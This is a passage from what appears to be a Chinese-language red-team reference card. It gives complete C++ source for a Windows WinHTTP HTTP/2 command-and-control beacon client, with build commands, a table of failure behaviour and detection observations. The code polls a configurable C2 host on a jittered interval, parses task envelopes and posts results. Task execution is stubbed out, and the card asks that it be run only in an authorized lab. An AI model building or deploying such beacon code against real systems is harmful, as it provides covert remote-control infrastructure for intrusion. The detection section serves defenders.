    if (s.empty()) return false;
    for (char c : s) if (c < '0' || c > '9') return false;
    errno = 0; v = std::strtoull(s.c_str(), nullptr, 10); return errno == 0;
}
bool valid_host(const std::string& h) {
    if (h.empty() || h.size() > 253) return false;
    for (char c : h) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '-' || c == ':';  // ':' 兼容 IPv6 字面量
        if (!ok) return false;
    }
    return true;
}
bool valid_uri(const std::string& u) {
    if (u.empty() || u.size() > 256 || u[0] != '/') return false;
    for (size_t k = 0; k < u.size(); ++k) {
        char c = u[k];
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '~' || c == '-' || c == '/';
        if (!ok || (c == '/' && k > 0 && u[k - 1] == '/')) return false;  // 禁止 ?/#/空格/连续 //
    }
    return true;
}
bool valid_token(const std::string& t) {
    if (t.size() < 16 || t.size() > 256) return false;
    for (char c : t) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '-' || c == '~';
        if (!ok) return false;
    }
    return true;
}
bool valid_hex16(const std::string& s) {
    if (s.size() != 16) return false;
    for (char c : s) if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    return true;
}
Config load_config(int argc, char** argv) {
    Config cfg;
    std::string cli_host, cli_port, cli_poll, cli_result, cli_interval, cli_mode, cli_cfg_path, cli_max_polls;
    for (int k = 1; k < argc; ++k) {
        std::string a = argv[k];
        auto need = [&](std::string& d) { if (k + 1 >= argc) fatal(1, "E_ARG", "missing value for " + a); d = argv[++k]; };
        if (a == "--selftest") cfg.selftest = true;
        else if (a == "--help") {
            std::printf("usage: HTTP2_WinHTTP [--selftest] [--config F] [--c2-host H] [--c2-port P]"
                        " [--uri-poll PATH] [--uri-result PATH] [--beacon-interval S] [--mode h2|h2c] [--max-polls N]\n");
            std::exit(0);
        } else if (a == "--c2-host") need(cli_host);
        else if (a == "--c2-port") need(cli_port);
        else if (a == "--uri-poll") need(cli_poll);
        else if (a == "--uri-result") need(cli_result);
        else if (a == "--beacon-interval") need(cli_interval);
        else if (a == "--mode") need(cli_mode);
        else if (a == "--config") need(cli_cfg_path);
        else if (a == "--max-polls") need(cli_max_polls);
        else fatal(1, "E_ARG", "unknown option: " + a);
    }
    // 配置入口：--config > CSKF_CONFIG > 编译默认；显式指定但不可读退出 1（E_ARG）。
    std::string path = cli_cfg_path;
    const char* env_cfg = std::getenv("CSKF_CONFIG");
    if (path.empty()) path = (env_cfg && *env_cfg) ? env_cfg : cfg.config_path;
    J cj; bool has_json = false;
    if (FILE* fp = std::fopen(path.c_str(), "rb")) {
        std::string text; char buf[4096]; size_t n = 0;
        while ((n = std::fread(buf, 1, sizeof(buf), fp)) > 0) {
            if (text.size() + n > kMaxConfigBytes) { std::fclose(fp); fatal(3, "E_JSON", "config exceeds 1 MiB"); }
            text.append(buf, n);
        }
        std::fclose(fp);
        std::string je; JParser p(text);
        if (!p.parse(cj, je) || cj.t != J::OBJ) fatal(3, "E_JSON", "config parse failed: " + je);
        has_json = true;
    } else if (!cli_cfg_path.empty() || (env_cfg && *env_cfg)) {
        fatal(1, "E_ARG", "explicit config path not readable: " + path);
    }
    auto pick_s = [&](const std::string& cli, const char* env, const char* key, const std::string& def) {
        if (!cli.empty()) return cli;
        const char* v = std::getenv(env);
        if (v && *v) return std::string(v);
        if (has_json) { const J* j = cj.find(key); if (j && j->t == J::STR && !j->s.empty()) return j->s; }
        return def;
    };
    auto pick_n = [&](const std::string& cli, const char* env, const char* key, uint64_t def) {
        uint64_t v = 0;
        if (!cli.empty()) { if (!parse_u64(cli, v)) fatal(3, "E_VERIFY", "bad CLI number"); return v; }
        const char* e = std::getenv(env);
        if (e && *e) { if (!parse_u64(e, v)) fatal(3, "E_VERIFY", std::string("bad env number: ") + env); return v; }
        if (has_json) {
            const J* j = cj.find(key);
            if (j && j->t == J::NUM) {
                if (!j->is_int || j->i < 0) fatal(3, "E_VERIFY", std::string("bad config number: ") + key);
                return static_cast<uint64_t>(j->i);
            }
            if (j) fatal(3, "E_VERIFY", std::string("wrong config type: ") + key);
        }
        return def;
    };
    cfg.host = pick_s(cli_host, "CSKF_C2_HOST", "c2_host", cfg.host);
    cfg.uri_poll = pick_s(cli_poll, "CSKF_URI_POLL", "uri_poll", cfg.uri_poll);
    cfg.uri_result = pick_s(cli_result, "CSKF_URI_RESULT", "uri_result", cfg.uri_result);
    cfg.mode = pick_s(cli_mode, "CSKF_MODE", "mode", cfg.mode);
    cfg.session_id = pick_s("", "CSKF_SESSION_ID", "session_id", cfg.session_id);
    cfg.auth_token = pick_s("", "CSKF_AUTH_TOKEN", "auth_token", "");  // 令牌禁止命令行与编译宏
    uint64_t port = pick_n(cli_port, "CSKF_C2_PORT", "c2_port", cfg.port);
    uint64_t interval = pick_n(cli_interval, "CSKF_BEACON_INTERVAL", "beacon_interval", cfg.interval);
    uint64_t max_polls = pick_n(cli_max_polls, "CSKF_MAX_POLLS", "max_polls", (uint64_t)cfg.max_polls);
    if (!valid_host(cfg.host) || port < 1 || port > 65535) fatal(1, "E_ARG", "invalid c2_host or c2_port");
    if (!valid_uri(cfg.uri_poll) || !valid_uri(cfg.uri_result)) fatal(1, "E_ARG", "invalid poll/result URI");
    if (interval < 1 || interval > 86400 || max_polls > 1000000) fatal(1, "E_ARG", "interval or max_polls out of range");
    if (cfg.mode != "h2" && cfg.mode != "h2c") fatal(1, "E_ARG", "mode must be h2 or h2c");
    if (!valid_hex16(cfg.session_id)) fatal(1, "E_ARG", "session_id must be 16 lowercase hex chars");
    if (!cfg.selftest && !valid_token(cfg.auth_token)) fatal(1, "E_ARG", "missing or invalid auth_token");
    cfg.port = (uint16_t)port; cfg.interval = (uint32_t)interval; cfg.max_polls = (int)max_polls;
    cfg.secure = (cfg.mode == "h2");
    g_session_id = cfg.session_id;
    g_remote_addr = cfg.host + ":" + std::to_string(cfg.port);
    return cfg;
}

// ---- WinHTTP 请求封装：h2 选项、版本核对、状态码判读与读体循环 ----
struct HandleCloser {  // RAII；按请求->连接->会话逆序释放
    HINTERNET h = nullptr;
    ~HandleCloser() { if (h) WinHttpCloseHandle(h); }
    HandleCloser& operator=(HINTERNET v) { if (h) WinHttpCloseHandle(h); h = v; return *this; }
    HandleCloser() = default;
    HandleCloser(const HandleCloser&) = delete;
    HandleCloser& operator=(const HandleCloser&) = delete;
};
struct Response {
    int status = 0;                 // WINHTTP_QUERY_STATUS_CODE 返回值
    std::string version;            // WINHTTP_QUERY_VERSION 返回值
    bool http2 = false;             // version 是否为 HTTP/2.0（或 HTTP/2）
    bool option_rejected = false;   // WinHttpSetOption 返回 ERROR_WINHTTP_INVALID_OPTION
    DWORD winerr = 0;               // 非 0 表示本地 WinHTTP 调用失败
    std::string body;               // WinHttpReadData 循环读出的响应体
};
bool query_string_header(HINTERNET hReq, DWORD info, std::wstring& out, DWORD& err) {
    DWORD len = 0;
    if (!WinHttpQueryHeaders(hReq, info, WINHTTP_HEADER_NAME_BY_INDEX,
                             WINHTTP_NO_OUTPUT_BUFFER, &len, WINHTTP_NO_HEADER_INDEX)) {
        err = GetLastError();
        if (err != ERROR_INSUFFICIENT_BUFFER) return false;  // 例如 HEADER_NOT_FOUND 按降级处理
    }
    if (len < sizeof(wchar_t) || len > 64 * 1024) { err = ERROR_INSUFFICIENT_BUFFER; return false; }
    std::vector<wchar_t> buf(len / sizeof(wchar_t) + 2, L'\0');
    DWORD blen = (DWORD)(buf.size() * sizeof(wchar_t));
    if (!WinHttpQueryHeaders(hReq, info, WINHTTP_HEADER_NAME_BY_INDEX,
                             buf.data(), &blen, WINHTTP_NO_HEADER_INDEX)) { err = GetLastError(); return false; }
    out.assign(buf.data());
    return true;
}
// 复用 hConnect 发一条 POST；所有本地错误经 Response.winerr 返回，便于上层退避。
Response winhttp_post(HINTERNET hConnect, const std::wstring& path, const std::string& body,
                      const Config& cfg, const char* purpose) {
    Response r;
    HandleCloser req;
    // WINHTTP_FLAG_SECURE 仅 h2 模式设置：启用 TLS 并由 Schannel 通过 ALPN 协商 h2；
    // h2c 模式不带该标志，走明文 prior-knowledge，服务端不支持时 WinHTTP 可能静默回落 HTTP/1.1。
    req.h = WinHttpOpenRequest(hConnect, L"POST", path.c_str(), nullptr,
                               WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                               cfg.secure ? WINHTTP_FLAG_SECURE : 0);
    if (!req.h) { r.winerr = GetLastError(); return r; }

    // 关键选项：0x1 = WINHTTP_PROTOCOL_FLAG_HTTP2，仅“允许”而非“强制” h2（HTTP/1.1 不可禁用）。
    // 必须在 WinHttpSendRequest 前设置；Windows 10 1803 以下或选项不支持时返回 FALSE 且
    // GetLastError()==ERROR_WINHTTP_INVALID_OPTION(12018)，视为系统不支持并回退 HTTP/1.1。
    DWORD proto = WINHTTP_PROTOCOL_FLAG_HTTP2;
    if (!WinHttpSetOption(req.h, WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL, &proto, sizeof(proto))) {
        DWORD e = GetLastError();
        if (e == ERROR_WINHTTP_INVALID_OPTION) {
            r.option_rejected = true; proto = 0;
            log_line("WARN", "protocol.unsupported", 0,
                     std::string(purpose) + ": WinHttpSetOption rejected WINHTTP_PROTOCOL_FLAG_HTTP2; fallback to HTTP/1.1",
                     "E_VERSION: ERROR_WINHTTP_INVALID_OPTION");
        } else { r.winerr = e; return r; }
    } else {
        log_line("INFO", "protocol.selected", 0,
                 std::string(purpose) + ": WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL=0x1 flag=" +
                 (cfg.secure ? "WINHTTP_FLAG_SECURE" : "h2c-prior-knowledge"));
    }
    // D04 §1.4/1.5：Bearer 令牌与 JSON 信封媒体类型；令牌不写日志。
    std::wstring auth = utf8_to_utf16("Authorization: Bearer " + cfg.auth_token);
    std::wstring ctype = L"Content-Type: application/json;charset=utf-8";
    if (!WinHttpAddRequestHeaders(req.h, auth.c_str(), -1L, WINHTTP_ADDREQ_FLAG_ADD) ||
        !WinHttpAddRequestHeaders(req.h, ctype.c_str(), -1L, WINHTTP_ADDREQ_FLAG_ADD)) {
        r.winerr = GetLastError(); return r;
    }
    // dwTotalLength 作为 Content-Length；同步模式下 body 须保留到 WinHttpReceiveResponse 完成。
    if (!WinHttpSendRequest(req.h, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            body.empty() ? WINHTTP_NO_REQUEST_DATA : const_cast<char*>(body.data()),
                            (DWORD)body.size(), (DWORD)body.size(), 0)) { r.winerr = GetLastError(); return r; }
    if (!WinHttpReceiveResponse(req.h, nullptr)) { r.winerr = GetLastError(); return r; }

    // 版本核对：WinHTTP 的 HTTP/2 响应在 WINHTTP_QUERY_VERSION 中呈 "HTTP/2.0"；
    // 不能因为设置了 WINHTTP_PROTOCOL_FLAG_HTTP2 就假定 ALPN/prior-knowledge 成功。
    DWORD herr = 0; std::wstring ver;
    if (query_string_header(req.h, WINHTTP_QUERY_VERSION, ver, herr)) {
        r.version = utf16_to_utf8(ver);
        r.http2 = (_wcsicmp(ver.c_str(), L"HTTP/2.0") == 0 || _wcsicmp(ver.c_str(), L"HTTP/2") == 0);
    } else { r.version = "UNKNOWN"; r.http2 = false; }  // HEADER_NOT_FOUND 同样视为降级
#ifdef WINHTTP_OPTION_HTTP_PROTOCOL_USED
    DWORD used = 0, ulen = sizeof(used);  // 辅助证据（0x1=HTTP/2），判定仍以版本头为准
    if (WinHttpQueryOption(req.h, WINHTTP_OPTION_HTTP_PROTOCOL_USED, &used, &ulen))
        log_line("DEBUG", "protocol.used", 0,
                 std::string(purpose) + ": WINHTTP_OPTION_HTTP_PROTOCOL_USED=0x" + std::to_string(used));
#endif
    if (!r.http2)
        log_line("WARN", "protocol.downgrade", 0, "negotiated " + r.version + ", expected HTTP/2.0",
                 "E_VERSION: version header " + r.version + ", expected HTTP/2.0");

    // WINHTTP_QUERY_FLAG_NUMBER 让 WinHttpQueryHeaders 返回 32 位整数状态码。
    DWORD status = 0, slen = sizeof(status);
    if (!WinHttpQueryHeaders(req.h, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                             WINHTTP_HEADER_NAME_BY_INDEX, &status, &slen, WINHTTP_NO_HEADER_INDEX)) {
        r.winerr = GetLastError(); return r;
    }
    r.status = (int)status;
    if (r.status == 204) return r;  // 204 No Content 无响应体（D04 §4.1），跳过读体循环

    // WinHttpReadData 循环：读到 0 字节才算响应结束；不可用 QueryDataAvailable 的 0 值判断结束。
    // 超过 D03 的 4 MiB 硬上限按 E_FRAME（退出码 3）终止，防止内存放大。
    std::vector<char> chunk(kReadChunk);
    while (true) {
        DWORD avail = 0;
        if (!WinHttpQueryDataAvailable(req.h, &avail)) { r.winerr = GetLastError(); return r; }
        if (avail == 0) break;
        DWORD want = std::min<DWORD>(avail, (DWORD)kReadChunk);
        if (r.body.size() + want > kMaxBodyBytes) fatal(3, "E_FRAME", "response body exceeds 4 MiB hard limit");
        DWORD got = 0;
        if (!WinHttpReadData(req.h, chunk.data(), want, &got)) { r.winerr = GetLastError(); return r; }
        if (got == 0) break;
        r.body.append(chunk.data(), got);
    }
    return r;
}

// ---- D03 信封构造与单分片校验 ----
std::string make_beacon(const Config& cfg) {  // POST <URI>/poll 的 beacon 信封（封装 A）
    return "{\"v\":1,\"type\":\"beacon\",\"sid\":\"" + json_escape(cfg.session_id) +
           "\",\"tid\":\"\",\"seq\":0,\"total\":1,\"enc\":\"json\",\"ts\":" +
           std::to_string(unix_ms_now()) + ",\"data\":{\"status\":\"idle\",\"load\":0}}";
}
std::string make_result(const Config& cfg, const std::string& tid, const std::string& proto) {
    return "{\"v\":1,\"type\":\"result\",\"sid\":\"" + json_escape(cfg.session_id) +
           "\",\"tid\":\"" + json_escape(tid) +
           "\",\"seq\":0,\"total\":1,\"enc\":\"json\",\"ts\":" + std::to_string(unix_ms_now()) +
           ",\"rc\":0,\"err\":\"E_OK\",\"data\":{\"status\":\"http2-skeleton\",\"protocol\":\"" +
           json_escape(proto) + "\"}}";
}
bool parse_envelope(const std::string& body, J& out, std::string& err) {
    JParser p(body);
    if (!p.parse(out, err)) return false;
    if (out.t != J::OBJ) { err = "E_JSON: envelope top level must be object"; return false; }
    const J* v = out.find("v");
    if (!v || v->t != J::NUM || !v->is_int || v->i != 1) { err = "E_VERSION: v must be 1"; return false; }
    const J* ty = out.find("type");
    if (!ty || ty->t != J::STR) { err = "E_TYPE: type missing"; return false; }
    const J* sid = out.find("sid"), *tid = out.find("tid");
    if (!sid || sid->t != J::STR || !valid_hex16(sid->s)) { err = "E_ARG: sid invalid"; return false; }
    if (!tid || tid->t != J::STR || (!tid->s.empty() && !valid_hex16(tid->s))) { err = "E_ARG: tid invalid"; return false; }
    const J* seq = out.find("seq"), *total = out.find("total"), *enc = out.find("enc");
    if (!seq || seq->t != J::NUM || !seq->is_int || !total || total->t != J::NUM || !total->is_int ||
        total->i < 1 || total->i > 1024 || seq->i < 0 || seq->i >= total->i) { err = "E_FRAG: seq/total invalid"; return false; }
    if (!enc || enc->t != J::STR || (enc->s != "utf8" && enc->s != "json" && enc->s != "b64")) {
        err = "E_ARG: enc invalid"; return false;
    }
    return true;  // 未知字段忽略（D03 §3.1）
}
bool sleep_interruptible(uint32_t ms) {  // 每 200ms 检查停止标志
    while (ms > 0) {
        if (g_stop) return false;
        uint32_t s = std::min<uint32_t>(ms, 200);
        SleepEx(s, TRUE); ms -= s;
    }
    return !g_stop;
}

// ---- 多路复用留接口：当前单流顺序提交，后续可在同一 hConnect 上并发多条 h2 流 ----
struct StreamSlot { std::string path, body, purpose; };
class StreamScheduler {
public:
    void enqueue(StreamSlot s) { pending_.push_back(std::move(s)); }
    bool submit(HINTERNET hConnect, const Config& cfg, Response& last) {
        for (const auto& s : pending_) {
            last = winhttp_post(hConnect, utf8_to_utf16(s.path), s.body, cfg, s.purpose.c_str());
            if (last.winerr != 0) return false;
        }
        pending_.clear(); return true;
    }
private:
    std::vector<StreamSlot> pending_;
};
}  // namespace

int main(int argc, char** argv) {
    try {
        Config cfg = load_config(argc, argv);
        if (cfg.selftest) {  // 只打印拟发请求与协议选项，不调用任何 WinHTTP 函数、不建连
            std::string scheme = cfg.secure ? "https" : "http";
            std::printf("selftest: mode=%s protocol_option=WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL"
                        " value=WINHTTP_PROTOCOL_FLAG_HTTP2(0x1) fallback=HTTP/1.1\n", cfg.mode.c_str());
            std::printf("selftest: flag=%s\n", cfg.secure ? "WINHTTP_FLAG_SECURE (TLS ALPN h2)"
                                                          : "none (h2c prior-knowledge)");
            std::printf("selftest: POST %s://%s:%u%s\n", scheme.c_str(), cfg.host.c_str(), cfg.port, cfg.uri_poll.c_str());
            std::printf("selftest: POST %s://%s:%u%s\n", scheme.c_str(), cfg.host.c_str(), cfg.port, cfg.uri_result.c_str());
            std::printf("selftest: interval=%u s auth_token=%s session_id=%s\n",
                        cfg.interval, cfg.auth_token.empty() ? "(unset)" : "***", cfg.session_id.c_str());
            std::printf("selftest: no network connection opened\n");
            return 0;
        }
        SetConsoleCtrlHandler(ctrl_handler, TRUE);
        log_line("INFO", "config.loaded", 0, "config loaded: auth_token=*** mode=" + cfg.mode);

        // 单个 WinHTTP 会话与连接对象：进程生命周期内只创建一次，所有轮询复用同一连接。
        HandleCloser hSession, hConnect;
        hSession.h = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                 WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession.h) fatal(2, "E_NET", "WinHttpOpen failed");
        if (!WinHttpSetTimeouts(hSession.h, kResolveTimeoutMs, kConnectTimeoutMs,
                                kSendTimeoutMs, kReceiveTimeoutMs)) fatal(2, "E_NET", "WinHttpSetTimeouts failed");
        hConnect.h = WinHttpConnect(hSession.h, utf8_to_utf16(cfg.host).c_str(), cfg.port, 0);
        if (!hConnect.h) fatal(2, "E_NET", "WinHttpConnect failed");
        log_line("INFO", "session.open", 0, "WinHTTP session and connect handle reused for all polls");

        int polls = 0, failures = 0, backoff = kBackoffBaseMs;
        while (!g_stop) {
            StreamScheduler sched;
            sched.enqueue({cfg.uri_poll, make_beacon(cfg), "poll"});
            Response r;
            ULONGLONG begun = GetTickCount64();
            if (!sched.submit(hConnect.h, cfg, r)) {  // 本地网络/超时/TLS 失败：退避重试，5 次退出
                const char* code = winhttp_err_code(r.winerr);
                int rc = rc_for_err(code);
                log_line("ERROR", "poll.error", rc,
                         "WinHTTP poll failed: " + std::to_string(r.winerr),
                         std::string(code) + ": WinHTTP error " + std::to_string(r.winerr),
                         -1, (int)(GetTickCount64() - begun));
                if (++failures >= kMaxFailures) fatal(rc, code, "consecutive poll failures reached limit");
                if (!sleep_interruptible((uint32_t)backoff)) break;
                backoff = std::min(backoff * 2, kBackoffCapMs);
                continue;
            }
            failures = 0; backoff = kBackoffBaseMs;
            int elapsed = (int)(GetTickCount64() - begun);
            if (r.status == 204) {  // 无任务、无响应体，正常 rc=0
                log_line("INFO", "poll.empty", 0, "no task pending", "", 0, elapsed);
            } else if (r.status == 200) {
                J env; std::string err;
                if (!parse_envelope(r.body, env, err)) {
                    std::string code = err.substr(0, err.find(':'));
                    fatal(rc_for_err(code), code, "invalid poll response envelope: " + err);
                }
                std::string type = env.find("type")->s;
                if (type == "task") {
                    const J *tid = env.find("tid"), *seq = env.find("seq"),
                            *total = env.find("total"), *enc = env.find("enc");
                    if (tid->s.empty()) fatal(3, "E_ARG", "task envelope has empty tid");
                    if (seq->i != 0 || total->i != 1) fatal(3, "E_FRAG", "multi-fragment task unsupported");
                    if (enc->s != "json") fatal(3, "E_TYPE", "task enc must be json in this card");
                    g_task_id = tid->s;
                    std::string cmd;
                    const J* data = env.find("data");
                    if (data && data->t == J::OBJ) {
                        const J* c = data->find("command");
                        if (c && c->t == J::STR) cmd = c->s;
                    }
                    log_line("INFO", "task.recv", 0, "task envelope parsed: command=" + clip(cmd, 64),
                             "", (int)r.body.size(), elapsed);
                    StreamScheduler out;
                    out.enqueue({cfg.uri_result, make_result(cfg, g_task_id, r.http2 ? "HTTP/2.0" : r.version), "result"});
                    Response rr; ULONGLONG rbegin = GetTickCount64();
                    if (!out.submit(hConnect.h, cfg, rr)) {
                        const char* code = winhttp_err_code(rr.winerr);
                        fatal(rc_for_err(code), code, "WinHTTP result post failed");
                    }
                    int relapsed = (int)(GetTickCount64() - rbegin);
                    if (rr.status == 200 || rr.status == 202)
                        log_line("INFO", "result.ok", 0, "result accepted by server", "", (int)rr.body.size(), relapsed);
                    else {
                        std::string code = err_from_status(rr.status);
                        log_line("ERROR", "result.rejected", rc_for_err(code),
                                 "result post rejected: status=" + std::to_string(rr.status),
                                 code, (int)rr.body.size(), relapsed);
                    }
                    g_task_id.clear();
                } else if (type == "error") {
                    const J* se = env.find("err");
                    std::string code = (se && se->t == J::STR) ? se->s : err_from_status(r.status);
                    log_line("ERROR", "poll.error", rc_for_err(code), "server error envelope on poll",
                             code, (int)r.body.size(), elapsed);
                } else fatal(3, "E_TYPE", "unexpected envelope type on /poll: " + type);
            } else if (r.status == 404) {  // E_NOT_FOUND（rc=1），退避重试，5 次后退出 1
                log_line("WARN", "poll.notfound", 1, "poll path or session not found (404)", "E_NOT_FOUND", 0, elapsed);
                if (++failures >= kMaxFailures) fatal(1, "E_NOT_FOUND", "poll returned 404 repeatedly");
                if (!sleep_interruptible((uint32_t)backoff)) break;
                backoff = std::min(backoff * 2, kBackoffCapMs);
                continue;
            } else {  // 429/5xx 退避重试，其余 4xx 立即按短码分类退出
                std::string code = err_from_status(r.status);
                int rc = rc_for_err(code);
                log_line("ERROR", "poll.rejected", rc, "unexpected poll status=" + std::to_string(r.status),
                         code, (int)r.body.size(), elapsed);
                if (r.status == 429 || r.status >= 500) {
                    if (++failures >= kMaxFailures) fatal(rc, code, "repeated transient poll failures");
                    if (!sleep_interruptible((uint32_t)backoff)) break;
                    backoff = std::min(backoff * 2, kBackoffCapMs);
                    continue;
                }
                fatal(rc, code, "poll rejected with status=" + std::to_string(r.status));
            }
            if (cfg.max_polls > 0 && ++polls >= cfg.max_polls) {
                log_line("INFO", "beacon.stop", 0, "max_polls reached"); return 0;
            }
            uint32_t jitter = (cfg.interval * kJitterPercent) / 100;
            uint32_t delay = cfg.interval + (polls % 2 == 0 ? jitter : 0) - (polls % 3 == 0 ? jitter / 2 : 0);
            if (!sleep_interruptible(delay)) break;
        }
        log_line("INFO", "beacon.stop", 0, "stopped by control signal");
        return 0;  // HandleCloser 按请求->连接->会话逆序释放
    } catch (const Fatal& f) {
        log_line("ERROR", "fatal", f.code, f.msg, f.err);
        return f.code;
    } catch (const std::exception& e) {
        log_line("ERROR", "fatal", 3, e.what(), "E_VERIFY");
        return 3;
    }
}
```
条件：仅在已授权的隔离靶场连接自建 HTTP/2（`h2` ALPN）或明文 prior-knowledge h2c 服务；`h2` 模式须先让测试机信任靶场 CA；`<AUTH_TOKEN>` 由 `CSKF_AUTH_TOKEN` 或未入库配置注入，不在源码、日志与命令行中出现。
检测/噪声：TLS ALPN=`h2` 且 JA4 a 段呈 h2 特征；代理/Zeek `http.log` 出现 `HTTP/2.0` 与 `:method`/`:path` 伪头（降级时为 `HTTP/1.1`）；Sysmon 3/22、WinHTTP ETW；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /O2 HTTP2_WinHTTP.cpp /link winhttp.lib`（MSVC 19.3x / VS 2022 17.x，Windows SDK 10.0.22621，Windows 10/11 x64；只生成源码，不提交 `.obj`/`.exe`）。

## 预期行为与失败分支

正常链路（`h2` 模式）：四层合并配置（`config.loaded`，`auth_token=***`）→ `WinHttpOpen` + `WinHttpSetTimeouts` + `WinHttpConnect` 一次（`session.open`）→ 每轮 `WinHttpOpenRequest` 带 `WINHTTP_FLAG_SECURE`、`WinHttpSetOption(WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL, 0x1)`（`protocol.selected`）→ `WinHttpSendRequest` / `WinHttpReceiveResponse` → `WinHttpQueryHeaders(WINHTTP_QUERY_VERSION)` 得 `HTTP/2.0` → `WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE)` 判 `204`（`poll.empty`）或 `200` 读体解析 `task` 信封（`task.recv`）→ `POST <URI_RESULT>` 得 `200`/`202`（`result.ok`）→ 按 `BEACON_INTERVAL ± 20%` 休眠 → 复用同一 `hConnect` 进入下一轮。版本不是 `HTTP/2.0` 时写 `protocol.downgrade` WARN 并继续，不中断轮询。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--selftest` | 只打印拟发请求、协议选项与配置摘要，不调用 WinHTTP、不建连；不要求 `<AUTH_TOKEN>` | 0 | `selftest: ... no network connection opened` |
| 未知参数、缺值、主机/URI/端口/间隔/会话 ID 非法、显式 `--config` 不存在 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 配置文件超 1 MiB、含 BOM、JSON 畸形、重复键、顶层非对象 | 立即退出 | 3 | `E_JSON`（`fatal`） |
| 配置字段类型不符、`CSKF_*` 数字解析失败 | 立即退出 | 3 | `E_VERIFY`（`fatal`） |
| 缺 `<AUTH_TOKEN>` 或长度/字符集不符（非 selftest） | 立即退出 | 1 | `E_ARG`（`fatal`） |
| `WinHttpSetOption(...)` 返回 `ERROR_WINHTTP_INVALID_OPTION`（低版本 Windows 或选项不支持） | `proto=0` 回退 HTTP/1.1，继续请求 | 不终止 | `WARN protocol.unsupported`，`err="E_VERSION: ERROR_WINHTTP_INVALID_OPTION"` |
| `WINHTTP_QUERY_VERSION` 不是 `HTTP/2.0`（服务端仅 ALPN `http/1.1`，或 h2c 静默回落） | 标记降级并告警，随后按状态码正常处理 | 不终止 | `WARN protocol.downgrade`，`err="E_VERSION: version header <实际版本>, expected HTTP/2.0"` |
| TLS 证书不受信任/主机名不匹配（`ERROR_WINHTTP_SECURE_FAILURE`） | 按本地失败退避重试，连续 5 次退出 | 3 | `E_VERIFY`（`poll.error`） |
| DNS 失败、连接被拒/重置、超时（`ERROR_WINHTTP_TIMEOUT`） | 指数退避 2/4/8/16/32 秒（上限 60 秒），连续 5 次退出 | 2 | `E_NET` 或 `E_TIMEOUT`（`poll.error`） |
| `/poll` 返回 `204` | 正常无任务，记录 `poll.empty` 后按间隔休眠 | — | `rc=0`，`bytes=0` |
| `/poll` 返回 `200` 且信封非法或 `total>1` / `enc!="json"` | 立即退出，不重试 | 3 | `E_JSON`/`E_VERSION`/`E_TYPE`/`E_FRAG`/`E_ARG` |
| `/poll` 返回 `404` | 退避重试，连续 5 次退出 | 1（达上限） | `E_NOT_FOUND`（`poll.notfound`） |
| `/poll` 返回 `401`/`400`/`413` 或其他 `4xx` | 立即退出；`error` 信封短码优先于状态码兜底 | 4/1/3 等 | `E_AUTH`/`E_PERM`/`E_ARG`/`E_FRAME` 等（`poll.error` / `poll.rejected`） |
| `/poll` 返回 `429`/`5xx` | 退避重试，连续 5 次退出 | 2 | `E_RATE_LIMIT`/`E_INTERNAL`（`poll.rejected`） |
| 响应体读循环超过 4 MiB 硬上限 | 立即退出，不继续读体 | 3 | `E_FRAME`（`fatal`） |
| `/result` 返回 `200`/`202` | 记录 `result.ok`，继续下一轮 | — | `rc=0` |
| `/result` 返回其他状态码或本地失败 | 立即退出 | 按短码分类 | 状态码兜底与 `E_NET`/`E_TIMEOUT` |
| Ctrl+C / Ctrl+Break / 达到 `--max-polls N` | ≤200ms 内停止，逆序关闭请求/连接/会话句柄后退出 | 0 | `beacon.stop` |

保留的差异与边界（按 D03 第 8.3 节写明，不自行新增信封字段）：

- 清单行 `<URI_POLL>`、`<URI_RESULT>` 映射为 D04 的 `<URI>/poll`、`<URI>/result`（默认 `/api/v1/poll`、`/api/v1/result`）；本卡不含 `/register`，`sid` 由 `CSKF_SESSION_ID` 或配置注入。
- 只用 D03 封装 A（HTTP JSON 文本），不发送 4 字节大端长度前缀；`beacon` 的 `data` 只含 `status`/`load`，不含 `ack_tid`。
- 单流轮询：`StreamScheduler` 当前顺序提交一条请求，未来多路复用在同一 `hConnect` 上扩展，不新开 WinHTTP 会话。
- 任务处理是骨架：只解析 `data.command` 写日志并回传固定 `result` 信封，不调用 `CreateProcess`、不写盘。
- `WinHttpOpen` 用 `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY`；回环地址通常绕过代理，若走系统代理则 HTTP/2 协商结果还取决于代理是否支持 h2 隧道。
- 明文 h2c 与 Windows 各版本 WinHTTP 对 prior-knowledge 的支持未在真实靶机实测，版本头核对正是为覆盖静默回落设计；是否达到 `HTTP/2.0` 需在隔离靶场确认。

## 对应检测观测

以下为写卡时按官方文档与库内检测资料整理的观测点；本卡未编译、未连接真实或靶场服务，具体事件字段与命中条件须在隔离靶场按 D15/D16 核对后回填。

- TLS 与 JA4：`h2` 模式在 TLS ClientHello 中声明 ALPN=`h2`，被动抓包/SSL 日志观察 `ALPN=h2`、SNI=`<C2_HOST>`、自签靶场证书链；客户端 JA4 a 段含 ALPN 首末值 `h2`，呈 h2 特征，b/c 段由 Schannel 与系统版本决定。JA4 只能说明握手参数组合，不能单独证明是本卡客户端。字段口径见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) §2.3 与 §3.4（`ja4` Zeek 插件 JA4/JA4S → `ssl.log`）。`h2c` 模式无 TLS 握手，因此无 ALPN/JA4，退化为明文 HTTP/2 帧伪头观测。
